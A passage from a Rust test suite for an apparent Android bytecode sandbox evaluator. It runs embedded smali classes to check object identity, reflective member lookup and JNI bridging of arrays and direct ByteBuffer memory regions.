    invoke-direct {v2, v1}, Ltest/OwnSet;-><init>(Ljava/util/List;)V
    new-instance v3, Ljava/util/HashSet;
    invoke-direct {v3, v1}, Ljava/util/HashSet;-><init>(Ljava/util/Collection;)V
    invoke-static {v0, v2, v3}, Ltest/OwnSet;->both(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v2}, Ljava/lang/Object;->hashCode()I
    move-result v4
    invoke-virtual {v3}, Ljava/lang/Object;->hashCode()I
    move-result v5
    sub-int/2addr v4, v5
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    # A set is no list.
    invoke-static {v0, v2, v1}, Ltest/OwnSet;->both(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V

    # Equal keys are two keys of an `IdentityHashMap`.
    new-instance v4, Ltest/OwnSet;
    invoke-direct {v4, v1}, Ltest/OwnSet;-><init>(Ljava/util/List;)V
    new-instance v5, Ljava/util/IdentityHashMap;
    invoke-direct {v5}, Ljava/util/IdentityHashMap;-><init>()V
    const-string v6, " one"
    invoke-interface {v5, v2, v6}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-interface {v5, v4, v6}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-interface {v5, v4, v6}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-interface {v5}, Ljava/util/Map;->size()I
    move-result v6
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-interface {v5, v2}, Ljava/util/Map;->remove(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-interface {v5, v2}, Ljava/util/Map;->containsKey(Ljava/lang/Object;)Z
    move-result v6
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

# Whether two equal strings are one object is not known here.
.method public static strings()V
    .registers 4
    new-instance v0, Ljava/util/IdentityHashMap;
    invoke-direct {v0}, Ljava/util/IdentityHashMap;-><init>()V
    const-string v1, "a"
    invoke-virtual {v0, v1, v1}, Ljava/util/IdentityHashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    const-string v2, "b"
    invoke-virtual {v2, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/util/IdentityHashMap;->get(Ljava/lang/Object;)Ljava/lang/Object;
    return-void
.end method
"#;

#[test]
fn own_sets_compare_by_value_and_identity_maps_by_reference() {
    assert_eq!(
        run_text("Ltest/OwnSet;", OWN_SET_SMALI),
        "truetrue0[a, b]falsefalse2 onefalse"
    );
    with_smali(&[("OwnSet.smali", OWN_SET_SMALI)], |p| {
        let lift = lift_fn(p);
        let strings = find_method(p, "Ltest/OwnSet;", "strings", "()V");
        let rep = eval_sandbox(p, &lift, None, None, &base_req(strings, vec![]));
        assert_eq!(rep.status, EvalStatus::Refused, "{rep:?}");
    })
    .expect("smali test ran");
}

const LOOKUP_SMALI: &str = r#"
.class public Ltest/Lookup;
.super Ljava/lang/Object;

.method public static direct()Ljava/lang/Object;
    .registers 1
    new-instance v0, Ljava/util/concurrent/locks/ReentrantReadWriteLock;
    invoke-direct {v0}, Ljava/util/concurrent/locks/ReentrantReadWriteLock;-><init>()V
    invoke-virtual {v0}, Ljava/util/concurrent/locks/ReentrantReadWriteLock;->readLock()Ljava/util/concurrent/locks/Lock;
    move-result-object v0
    return-object v0
.end method

# `getMethod` names no return type, and the class has two such methods.
.method public static reflective()Ljava/lang/Object;
    .registers 6
    const/4 v5, 0x0
    const-class v0, Ljava/util/concurrent/locks/ReentrantReadWriteLock;
    new-array v1, v5, [Ljava/lang/Class;
    const-string v2, "readLock"
    invoke-virtual {v0, v2, v1}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v2
    invoke-virtual {v0, v1}, Ljava/lang/Class;->getConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v0
    new-array v1, v5, [Ljava/lang/Object;
    invoke-virtual {v0, v1}, Ljava/lang/reflect/Constructor;->newInstance([Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v0
    invoke-virtual {v2, v0, v1}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v0
    return-object v0
.end method

.method public static name(Ljava/lang/Object;)Ljava/lang/String;
    .registers 2
    invoke-virtual {p0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static names()Ljava/lang/String;
    .registers 2
    invoke-static {}, Ltest/Lookup;->direct()Ljava/lang/Object;
    move-result-object v0
    invoke-static {v0}, Ltest/Lookup;->name(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    invoke-static {}, Ltest/Lookup;->reflective()Ljava/lang/Object;
    move-result-object v1
    invoke-static {v1}, Ltest/Lookup;->name(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

# No `LinkedHashSet` has this constructor.
.method public static badDirect()V
    .registers 2
    new-instance v0, Ljava/util/LinkedHashSet;
    const-string v1, "x"
    invoke-direct {v0, v1}, Ljava/util/LinkedHashSet;-><init>(Ljava/lang/String;)V
    return-void
.end method

.method public static badReflective()V
    .registers 4
    const/4 v0, 0x1
    new-array v0, v0, [Ljava/lang/Class;
    const/4 v1, 0x0
    const-class v2, Ljava/lang/String;
    aput-object v2, v0, v1
    const-class v1, Ljava/util/LinkedHashSet;
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    return-void
.end method
"#;

/// Calls, reflection and JNI find the same members of a modelled class, and none of them asks
/// the JVM helper for a constructor the class does not have.
#[test]
fn members_of_modelled_classes_resolve_alike_with_a_helper_session() {
    #[derive(Default)]
    struct CountingSession(AtomicUsize);
    impl JdkSession for CountingSession {
        fn open_session(&self) -> Result<u64, JdkFailure> {
            Ok(1)
        }
        fn call(&self, _: u64, _: &SessionCall) -> Result<SessionReply, JdkFailure> {
            self.0.fetch_add(1, Ordering::SeqCst);
            Ok(SessionReply::Refused("asked".into()))
        }
        fn close_session(&self, _: u64) -> Result<(), JdkFailure> {
            Ok(())
        }
    }

    const LOCK: &str = "Ljava/util/concurrent/locks/ReentrantReadWriteLock;";
    const READ_LOCK: &str = "java.util.concurrent.locks.ReentrantReadWriteLock$ReadLock";
    with_smali(&[("Lookup.smali", LOOKUP_SMALI)], |p| {
        let lift = lift_fn(p);
        let helper = CountingSession::default();
        let mut sess = SandboxSession::new(p, &lift, Some(&helper), None, SandboxPolicy::default());
        let names = find_method(p, "Ltest/Lookup;", "names", "()Ljava/lang/String;");
        let rep = sess.call(&base_req(names, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            format!("{READ_LOCK}{READ_LOCK}")
        );
        let name = sess.with_jni_view(50_000, 64, &[], true, |vm| {
            let lock = vm.new_object(LOCK, "()V", &[])?;
            let desc = "()Ljava/util/concurrent/locks/Lock;";
            let read = vm.call_method(LOCK, "readLock", desc, false, &[lock])?;
            let desc = "(Ljava/lang/Object;)Ljava/lang/String;";
            vm.call_method("Ltest/Lookup;", "name", desc, true, &[read.unwrap()])
        });
        assert_eq!(wire_text(name.unwrap().as_ref().unwrap()), READ_LOCK);

        for bad in ["badDirect", "badReflective"] {
            let rep = sess.call(&base_req(
                find_method(p, "Ltest/Lookup;", bad, "()V"),
                vec![],
            ));
            assert_eq!(rep.response.status, EvalStatus::Refused, "{bad}: {rep:?}");
            assert!(
                rep.missing_env.iter().any(|m| {
                    m.class == "Ljava/util/LinkedHashSet;"
                        && m.name == "<init>"
                        && m.descriptor == "(Ljava/lang/String;)V"
                }),
                "{bad}: {rep:?}"
            );
        }
        sess.with_jni_view(50_000, 64, &[], true, |vm| {
            let text = [WireValue::string("x")];
            assert!(
                vm.new_object("Ljava/util/LinkedHashSet;", "(Ljava/lang/String;)V", &text)
                    .is_err()
            );
            // An app's subclass calls this constructor; the class itself is abstract.
            assert!(vm.new_object("Ljava/util/TimerTask;", "()V", &[]).is_err());
        });
        assert_eq!(helper.0.load(Ordering::SeqCst), 0);
    })
    .expect("smali test ran");
}

const BOX_SMALI: &str = r"
.class public Ltest/Box;
.super Ljava/lang/Object;

.field private static kept:Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    .registers 4
    const/4 v0, 0x0
    if-ne p1, p2, :other
    const/4 v0, 0x1
    :other
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method private static twice(Ljava/lang/StringBuilder;I)V
    .registers 4
    invoke-static {p1}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v0
    invoke-static {p1}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v1
    invoke-static {p0, v0, v1}, Ltest/Box;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const/16 v1, -0x81
    invoke-static {v0, v1}, Ltest/Box;->twice(Ljava/lang/StringBuilder;I)V
    const/16 v1, -0x80
    invoke-static {v0, v1}, Ltest/Box;->twice(Ljava/lang/StringBuilder;I)V
    const/16 v1, 0x7f
    invoke-static {v0, v1}, Ltest/Box;->twice(Ljava/lang/StringBuilder;I)V
    const/16 v1, 0x80
    invoke-static {v0, v1}, Ltest/Box;->twice(Ljava/lang/StringBuilder;I)V

    # `new Integer(5)` is another object, equal to the shared one, and leaves that alone.
    const/4 v1, 0x5
    invoke-static {v1}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v2
    new-instance v3, Ljava/lang/Integer;
    invoke-direct {v3, v1}, Ljava/lang/Integer;-><init>(I)V
    invoke-static {v0, v2, v3}, Ltest/Box;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v3, v3}, Ltest/Box;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v1}, Ltest/Box;->twice(Ljava/lang/StringBuilder;I)V
    invoke-virtual {v2, v3}, Ljava/lang/Integer;->equals(Ljava/lang/Object;)Z
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/Integer;->hashCode()I
    move-result v4
    invoke-virtual {v3}, Ljava/lang/Integer;->intValue()I
    move-result v5
    add-int/2addr v4, v5
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    # A `Long` of the same value is no `Integer`, and `Boolean.TRUE` is what `valueOf` gives.
    const-wide/16 v4, 0x5
    invoke-static {v4, v5}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;
    move-result-object v4
    invoke-static {v0, v2, v4}, Ltest/Box;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    const/4 v4, 0x1
    invoke-static {v4}, Ljava/lang/Boolean;->valueOf(Z)Ljava/lang/Boolean;
    move-result-object v4
    sget-object v5, Ljava/lang/Boolean;->TRUE:Ljava/lang/Boolean;
    invoke-static {v0, v4, v5}, Ltest/Box;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V

    # The box of an earlier call, `null` in the first one.
    sget-object v4, Ltest/Box;->kept:Ljava/lang/Object;
    invoke-static {v0, v2, v4}, Ltest/Box;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    sput-object v2, Ltest/Box;->kept:Ljava/lang/Object;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static isFive(Ljava/lang/Object;)Z
    .registers 2
    const/4 v0, 0x5
    invoke-static {v0}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v0
    if-ne p0, v0, :no
    const/4 v0, 0x1
    return v0
    :no
    const/4 v0, 0x0
    return v0
.end method
";

#[test]
fn boxes_have_androids_identity_in_a_session() {
    with_smali(&[("Box.smali", BOX_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Box;", "run", "()Ljava/lang/String;");
        for _ in 0..2 {
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
            for expected in ["0110011true10010", "0110011true10011"] {
                let rep = sess.call(&base_req(run, vec![]));
                assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
                assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), expected);
            }
            // A box given as a value does not say which object it was, only which it was not.
            let is_five = find_method(p, "Ltest/Box;", "isFive", "(Ljava/lang/Object;)Z");
            let boxed = |n| WireValue::Object {
                ty: "Ljava/lang/Integer;".into(),
                build: vec![dexrs_plugin::BuildStep {
                    member: MemberRef::new(
                        "Ljava/lang/Integer;",
                        "valueOf",
                        "(I)Ljava/lang/Integer;",
                    ),
                    args: vec![WireValue::Int(n)],
                }],
            };
            let rep = sess.call(&base_req(is_five, vec![boxed(5)]));
            assert_eq!(rep.response.status, EvalStatus::Refused, "{rep:?}");
            let rep = sess.call(&base_req(is_five, vec![boxed(6)]));
            assert_eq!(
                rep.response.value,
                Some(WireValue::Boolean(false)),
                "{rep:?}"
            );
        }
    })
    .expect("smali test ran");
}

#[test]
fn wave0_three_way_array_merge_and_external_direct_has_array_false() {
    struct MergeBridge;
    impl JniBridgeHost for MergeBridge {
        fn load_library(
            &self,
            _: &str,
            _: bool,
            _: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }
        fn call_native(
            &self,
            _: &NativeCall,
            _: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            unreachable!()
        }
        fn call_native_ex(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<dexrs_vm::NativeCallResult, Refusal> {
            match call.name.as_str() {
                "merge" => {
                    // Inner Java callback writes index 1 of the same array while native edited index 0.
                    vm.call_method("Ltest/W0;", "touchIndex1", "()V", true, &[])?;
                    Ok(dexrs_vm::NativeCallResult {
                        value: None,
                        mutated_args: vec![(0, WireValue::Array(WireArray::Byte(vec![0x11, 2])))],
                        thrown_exception: None,
                    })
                }
                "externalBuf" => Ok(dexrs_vm::NativeCallResult {
                    value: Some(WireValue::Object {
                        ty: "Ljava/nio/ByteBuffer;".into(),
                        build: vec![dexrs_plugin::BuildStep {
                            member: dexrs_plugin::MemberRef::new(
                                "Ldexrs/JniRef;",
                                "directBuffer",
                                "([B)Ljava/nio/ByteBuffer;",
                            ),
                            args: vec![WireValue::Array(WireArray::Byte(vec![1, 2, 3, 4]))],
                        }],
                    }),
                    ..Default::default()
                }),
                _ => Err(Refusal::new(Reason::Unmodelled, "unexpected native")),
            }
        }
    }

    let smali = r".class public Ltest/W0;
.super Ljava/lang/Object;
.field public static buf:[B

.method public static native merge([B)V
.end method

.method public static native externalBuf()Ljava/nio/ByteBuffer;
.end method

.method public static touchIndex1()V
    .registers 3
    sget-object v0, Ltest/W0;->buf:[B
    const/4 v1, 0x1
    const/16 v2, 0x22
    aput-byte v2, v0, v1
    return-void
.end method

.method public static runMerge()[B
    .registers 3
    const/4 v0, 0x2
    new-array v0, v0, [B
    const/4 v1, 0x0
    const/4 v2, 0x1
    aput-byte v2, v0, v1
    const/4 v1, 0x1
    const/4 v2, 0x2
    aput-byte v2, v0, v1
    sput-object v0, Ltest/W0;->buf:[B
    invoke-static {v0}, Ltest/W0;->merge([B)V
    return-object v0
.end method

.method public static runHasArray()Z
    .registers 1
    invoke-static {}, Ltest/W0;->externalBuf()Ljava/nio/ByteBuffer;
    move-result-object v0
    invoke-virtual {v0}, Ljava/nio/Buffer;->hasArray()Z
    move-result v0
    return v0
.end method
";
    with_smali(&[("W0.smali", smali)], |p| {
        let lift = lift_fn(p);
        let bridge = MergeBridge;
        let mut sess =
            SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
                .with_jni_bridge(&bridge);
        let m_merge = find_method(p, "Ltest/W0;", "runMerge", "()[B");
        let rep = sess.call(&base_req(m_merge, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            rep.response.value,
            Some(WireValue::Array(WireArray::Byte(vec![0x11, 0x22])))
        );
        let m_has = find_method(p, "Ltest/W0;", "runHasArray", "()Z");
        let rep = sess.call(&base_req(m_has, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(rep.response.value, Some(WireValue::Boolean(false)));
    })
    .expect("smali test ran");
}

#[test]
fn wave1_hierarchy_hooks_and_bridged_array_identity_sync() {
    struct Wave1Bridge;

    impl JniBridgeHost for Wave1Bridge {
        fn supports_bridged_memory(&self) -> bool {
            true
        }

        fn load_library(
            &self,
            _: &str,
            _: bool,
            _: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            assert_eq!(call.name, "inspect");
            let obj = &call.args[0];
            let arr = &call.args[1];

            // Hierarchy delegation
            assert_eq!(
                vm.superclass_of("Ltest/Sub;"),
                Some(Some("Ltest/Base;".to_owned()))
            );
            assert_eq!(vm.superclass_of("Ljava/lang/Object;"), Some(None));
            assert_eq!(
                vm.is_assignable_from("Ltest/Sub;", "Ltest/Base;"),
                Some(true)
            );
            assert_eq!(
                vm.is_assignable_from("Ltest/Sub;", "Ltest/Iface;"),
                Some(true)
            );
            assert_eq!(
                vm.is_assignable_from("Ltest/Base;", "Ltest/Sub;"),
                Some(false)
            );
            assert_eq!(
                vm.is_assignable_from("[Ljava/lang/String;", "[Ljava/lang/Object;"),
                Some(true)
            );
            assert_eq!(vm.is_instance_of(obj, "Ltest/Base;"), Some(true));
            assert_eq!(vm.is_instance_of(obj, "Ltest/Iface;"), Some(true));
            assert_eq!(vm.is_instance_of(obj, "Ljava/lang/String;"), Some(false));

            // Bridged array arrives wrapped in JniRef.array(obj_id, [B)
            let arr_id = match arr {
                WireValue::Object { build, .. } => {
                    let [step] = build.as_slice() else {
                        panic!("expected single JniRef.array step: {arr:?}");
                    };
                    assert_eq!(&*step.member.class, "Ldexrs/JniRef;");
                    assert_eq!(&*step.member.name, "array");
                    assert_eq!(&*step.member.descriptor, "(ILjava/lang/Object;)Ljava/lang/Object;");
                    match step.args.as_slice() {
                        [WireValue::Int(id), WireValue::Array(WireArray::Byte(b))] => {
                            assert_eq!(b, &[1, 2, 3]);
                            *id as u32
                        }
                        other => panic!("unexpected JniRef.array args: {other:?}"),
                    }
                }
                other => panic!("expected JniRef.array wrapper: {other:?}"),
            };

            // Initially no dirty arrays.
            assert!(vm.take_dirty_bridged_arrays().is_empty());

            // Java mutates index 1 -> shows up in take_dirty_bridged_arrays().
            vm.call_method("Ltest/W1;", "mutate", "()V", true, &[])?;
            let dirty = vm.take_dirty_bridged_arrays();
            assert_eq!(dirty.len(), 1);
            assert_eq!(dirty[0].0, arr_id);
            assert_eq!(dirty[0].1, WireValue::Array(WireArray::Byte(vec![1, 0x55, 3])));
            assert!(vm.take_dirty_bridged_arrays().is_empty());

            // Native updates index 2 in place without re-marking dirty.
            vm.apply_bridged_array_update(
                arr_id,
                &WireValue::Array(WireArray::Byte(vec![1, 0x55, 0x77])),
            );
            assert!(vm.take_dirty_bridged_arrays().is_empty());
            Ok(None)
        }
    }

    let base_smali = r#"
.class public Ltest/Base;
.super Ljava/lang/Object;
"#;
    let iface_smali = r#"
.class public interface abstract Ltest/Iface;
.super Ljava/lang/Object;
"#;
    let sub_smali = r#"
.class public Ltest/Sub;
.super Ltest/Base;
.implements Ltest/Iface;
.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
"#;
    let w1_smali = r#"
.class public Ltest/W1;
.super Ljava/lang/Object;
.field private static arr:[B

.method public static native inspect(Ljava/lang/Object;[B)V
.end method

.method public static mutate()V
    .registers 3
    sget-object v0, Ltest/W1;->arr:[B
    const/4 v1, 0x1
    const/16 v2, 0x55
    aput-byte v2, v0, v1
    return-void
.end method

.method public static run()[B
    .registers 4
    new-instance v0, Ltest/Sub;
    invoke-direct {v0}, Ltest/Sub;-><init>()V
    const/4 v1, 0x3
    new-array v1, v1, [B
    const/4 v2, 0x0
    const/4 v3, 0x1
    aput-byte v3, v1, v2
    const/4 v2, 0x1
    const/4 v3, 0x2
    aput-byte v3, v1, v2
    const/4 v2, 0x2
    const/4 v3, 0x3
    aput-byte v3, v1, v2
    sput-object v1, Ltest/W1;->arr:[B
    invoke-static {v0, v1}, Ltest/W1;->inspect(Ljava/lang/Object;[B)V
    return-object v1
.end method
"#;
    with_smali(
        &[
            ("Base.smali", base_smali),
            ("Iface.smali", iface_smali),
            ("Sub.smali", sub_smali),
            ("W1.smali", w1_smali),
        ],
        |p| {
            let lift = lift_fn(p);
            let bridge = Wave1Bridge;
            let mut sess =
                SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
                    .with_jni_bridge(&bridge);
            let m_run = find_method(p, "Ltest/W1;", "run", "()[B");
            let rep = sess.call(&base_req(m_run, vec![]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                rep.response.value,
                Some(WireValue::Array(WireArray::Byte(vec![1, 0x55, 0x77])))
            );
        },
    )
    .expect("smali test ran");
}

#[test]
fn wave2_shared_regions_slice_view_native_identity_detach_and_epoch() {
    struct Wave2Bridge;

    impl JniBridgeHost for Wave2Bridge {
        fn supports_bridged_memory(&self) -> bool {
            true
        }

        fn load_library(
            &self,
            _: &str,
            _: bool,
            _: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            match call.name.as_str() {
                "inspectDirect" => {
                    let unwrap = |w: &WireValue| match w {
                        WireValue::Object { build, .. } => match build[0].args.as_slice() {
                            [
                                WireValue::Int(id),
                                WireValue::Int(off),
                                WireValue::Int(len),
                                WireValue::Int(epoch),
                                WireValue::Boolean(ro),
                            ] => (*id as u32, *off as usize, *len as usize, *epoch as u32, *ro),
                            other => panic!("unexpected regionRef args: {other:?}"),
                        },
                        other => panic!("expected regionRef sentinel: {other:?}"),
                    };
                    let (id1, off1, len1, epoch1, ro1) = unwrap(&call.args[0]);
                    let (id2, off2, len2, epoch2, ro2) = unwrap(&call.args[1]);
                    assert_eq!(id1, id2, "base and slice share one RegionId");
                    // Android allocateDirect(64) backs onto byte[64 + 7] at DIRECT_OFFSET = 4.
                    assert_eq!((off1, len1, ro1), (4, 64, false));
                    assert_eq!((off2, len2, ro2), (12, 56, false));
                    assert_eq!(epoch1, epoch2);
                    assert!(vm.is_instance_of(&call.args[0], "Ljava/nio/ByteBuffer;") == Some(true));

                    // First drain delivers the full newly bound backing array (64 + 7 = 71).
                    let dirty = vm.take_dirty_regions();
                    assert_eq!(dirty.len(), 1);
                    assert!(dirty[0].is_new);
                    assert_eq!(dirty[0].id, id1);
                    assert_eq!(dirty[0].len, 71);

                    // Exact byte-range mutation via slice.asIntBuffer().put(0, 0x11223344) -> [12..16]
                    vm.call_method("Ltest/W2;", "putViaView", "()V", true, &[])?;
                    let dirty = vm.take_dirty_regions();
                    assert_eq!(dirty.len(), 1);
                    assert!(!dirty[0].is_new);
                    assert_eq!(dirty[0].spans, vec![(12, vec![0x11, 0x22, 0x33, 0x44])]);

                    // Native delta writeback at backing offset 4 (buffer index 0) does NOT echo back.
                    vm.apply_region_deltas(&[dexrs_vm::region::NativeRegionDelta {
                        id: id1,
                        detached: false,
                        spans: vec![(4, vec![0xaa, 0xbb])],
                    }]);
                    assert!(vm.take_dirty_regions().is_empty());

                    // Raw `.array()` mutation triggers full-region dirty fallback.
                    vm.call_method("Ltest/W2;", "mutateRawArray", "()V", true, &[])?;
                    let dirty = vm.take_dirty_regions();
                    assert_eq!(dirty.len(), 1);
                    assert_eq!(dirty[0].spans.len(), 1);
                    assert_eq!(dirty[0].spans[0].0, 0);
                    assert_eq!(dirty[0].spans[0].1.len(), 71);
                    assert_eq!(dirty[0].spans[0].1[9], 0x7f);

                    // Native region registration, canonical identity, and detach.
                    let native_id = 0x8000_0001u32;
                    vm.register_native_region(native_id, &[1, 2, 3, 4])?;
                    let nref = WireValue::Object {
                        ty: "Ljava/nio/ByteBuffer;".into(),
                        build: vec![dexrs_plugin::BuildStep {
                            member: dexrs_plugin::MemberRef::new(
                                "Ldexrs/JniRef;",
                                "regionRef",
                                "(IIIIZ)Ljava/nio/ByteBuffer;",
                            ),
                            args: vec![
                                WireValue::Int(native_id as i32),
                                WireValue::Int(0),
                                WireValue::Int(4),
                                WireValue::Int(epoch1 as i32),
                                WireValue::Boolean(false),
                            ],
                        }],
                    };
                    let same = vm.call_method(
                        "Ltest/W2;",
                        "checkSame",
                        "(Ljava/nio/ByteBuffer;Ljava/nio/ByteBuffer;)Z",
                        true,
                        &[nref.clone(), nref.clone()],
                    )?;
                    assert_eq!(same, Some(WireValue::Boolean(true)));
                    vm.apply_region_deltas(&[dexrs_vm::region::NativeRegionDelta {
                        id: native_id,
                        detached: true,
                        spans: Vec::new(),
                    }]);
                    // Detached region does not panic and emits no further dirty spans.
                    assert!(vm.take_dirty_regions().is_empty());

                    // Reset bumps session_epoch so old regionRef is rejected.
                    vm.reset_regions();
                    let stale_res = vm.call_method(
                        "Ltest/W2;",
                        "checkSame",
                        "(Ljava/nio/ByteBuffer;Ljava/nio/ByteBuffer;)Z",
                        true,
                        &[nref.clone(), nref],
                    );
                    assert!(stale_res.is_err(), "expected stale region epoch rejection");
                    Ok(None)
                }
                other => panic!("unexpected native call: {other}"),
            }
        }
    }

    let smali = r#"
.class public Ltest/W2;
.super Ljava/lang/Object;
.field private static base:Ljava/nio/ByteBuffer;
.field private static sliced:Ljava/nio/ByteBuffer;

.method public static native inspectDirect(Ljava/nio/ByteBuffer;Ljava/nio/ByteBuffer;)V
.end method

.method public static putViaView()V
    .registers 3
    sget-object v0, Ltest/W2;->sliced:Ljava/nio/ByteBuffer;
    invoke-virtual {v0}, Ljava/nio/ByteBuffer;->asIntBuffer()Ljava/nio/IntBuffer;
    move-result-object v0
    const/4 v1, 0x0
    const v2, 0x11223344
    invoke-virtual {v0, v1, v2}, Ljava/nio/IntBuffer;->put(II)Ljava/nio/IntBuffer;
    return-void
.end method

.method public static mutateRawArray()V
    .registers 3
    sget-object v0, Ltest/W2;->base:Ljava/nio/ByteBuffer;
    invoke-virtual {v0}, Ljava/nio/Buffer;->array()Ljava/lang/Object;
    move-result-object v0
    check-cast v0, [B
    const/16 v1, 0x9
    const/16 v2, 0x7f
    aput-byte v2, v0, v1
    return-void
.end method

.method public static checkSame(Ljava/nio/ByteBuffer;Ljava/nio/ByteBuffer;)Z
    .registers 2
    if-ne p0, p1, :not_same
    const/4 p0, 0x1
    return p0
:not_same
    const/4 p0, 0x0
    return p0
.end method

.method public static run()[B
    .registers 4
    const/16 v0, 0x40
    invoke-static {v0}, Ljava/nio/ByteBuffer;->allocateDirect(I)Ljava/nio/ByteBuffer;
    move-result-object v0
    sput-object v0, Ltest/W2;->base:Ljava/nio/ByteBuffer;
    const/16 v1, 0x8
    invoke-virtual {v0, v1}, Ljava/nio/Buffer;->position(I)Ljava/nio/Buffer;
    invoke-virtual {v0}, Ljava/nio/ByteBuffer;->slice()Ljava/nio/ByteBuffer;
    move-result-object v1
    sput-object v1, Ltest/W2;->sliced:Ljava/nio/ByteBuffer;
    const/4 v2, 0x0
    invoke-virtual {v0, v2}, Ljava/nio/Buffer;->position(I)Ljava/nio/Buffer;
    invoke-static {v0, v1}, Ltest/W2;->inspectDirect(Ljava/nio/ByteBuffer;Ljava/nio/ByteBuffer;)V
    const/4 v2, 0x6
    new-array v2, v2, [B
    const/4 v3, 0x0
    invoke-virtual {v0, v3}, Ljava/nio/ByteBuffer;->get(I)B
    move-result v1
    aput-byte v1, v2, v3
    const/4 v3, 0x1
    invoke-virtual {v0, v3}, Ljava/nio/ByteBuffer;->get(I)B
    move-result v1
    aput-byte v1, v2, v3
    const/4 v3, 0x2
    const/16 v1, 0x8
    invoke-virtual {v0, v1}, Ljava/nio/ByteBuffer;->get(I)B
    move-result v1
    aput-byte v1, v2, v3
    const/4 v3, 0x3
